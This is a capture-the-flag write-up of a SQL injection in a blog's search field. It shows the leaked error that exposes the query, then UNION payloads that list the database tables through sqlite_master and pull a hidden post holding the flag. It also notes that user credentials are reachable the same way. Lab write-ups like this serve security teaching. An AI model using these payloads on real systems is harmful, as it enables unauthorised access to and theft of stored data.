# Challenge `Wow, it can't be more juicy than this!` writeup

- **Vulnerability**: What type of vulnerability is being exploited
  SQL Injection (Union Query Attack)
  - User input from the search field is directly concatenated into a SQL query without proper sanitization or parameterized statements
- **Where**: Where is the vulnerability present
  Search parameter
- **Impact**: What results of exploiting this vulnerability
  - Complete compromise of database confidentiality: allows attacker to query arbitrary tables in the database

## Steps to reproduce

1. Test for SQL injection vulnerability by entering `' test` in the search field
  - Error reveals query structure and 3-column result set
  ```
  (sqlite3.OperationalError) near "test": syntax error [SQL: SELECT id, title, content FROM blog_post WHERE title LIKE '%' test%' OR content LIKE '%' test%'] (Background on this error at: https://sqlalche.me/e/14/e3q8)
  ```
  so the sql code is:
  ```sql
  SELECT id, title, content FROM blog_post WHERE title LIKE '%{user_input}%' OR content LIKE '%{user_input}%'
  ```
2. Enumerate database tables using UNION injection:
  ```sql
  ' UNION SELECT null, name, sql FROM sqlite_master WHERE type='table' --
  ```

  - We chose `sqlite_master` because it stores metadata about all database objects

  - `sqlite_master` Structure
    | Column | Type | Description |
    |--------|------|-------------|
    | `type` | text | Object type (table, index, view, trigger) |
    | `name` | text | Object name |
    | `tbl_name` | text | Associated table name |
    | `rootpage` | integer | Root page number in database file |
    | `sql` | text | SQL statement used to create the object |

  - The UNION requires matching column counts:
    - **Original query columns**: `id`, `title`, `content` (3 columns)
    - **Injected query columns**: `null`, `name`, `sql` (3 columns)
    - First column uses `null` as a placeholder to match the numeric `id` field

  - `'` - Closes the original string
  - `UNION` - Combines results from two queries 
  - `--` - SQL comment that removes everything after it 

  - The Complete Executed Query
  ```sql
  SELECT id, title, content 
  FROM blog_post 
  WHERE title LIKE '' 
  UNION 
  SELECT null, name, sql 
  FROM sqlite_master 
  WHERE type='table' --
  ```

  - This returns all the previous blogs and all the tables with `name` being the `title` and their `sql` as `content`:
    - blog_post
      ```sql
      CREATE TABLE blog_post ( id INTEGER NOT NULL, title TEXT, content TEXT, PRIMARY KEY (id), UNIQUE (title) )
      ```
    - secret_blog_post
      ```sql
      CREATE TABLE secret_blog_post ( id INTEGER NOT NULL, title TEXT, content TEXT, PRIMARY KEY (id), UNIQUE (title) )
      ```
    - user
      ```sql
      CREATE TABLE user ( id INTEGER NOT NULL, username TEXT, password TEXT, bio TEXT, age INTEGER, tokens INTEGER, jackpot_val INTEGER, PRIMARY KEY (id), UNIQUE (username) )
      ```


3. Extract hidden blog post from `secret_blog_post` table:
  ```sql
  ' UNION SELECT id, title, content FROM secret_blog_post --
  ```
  - Reveals blog post titled "Reminder" with flag in content
  - Altought we simply used to get the blogs from an hidden blog table we have access to much more sensitive data like users.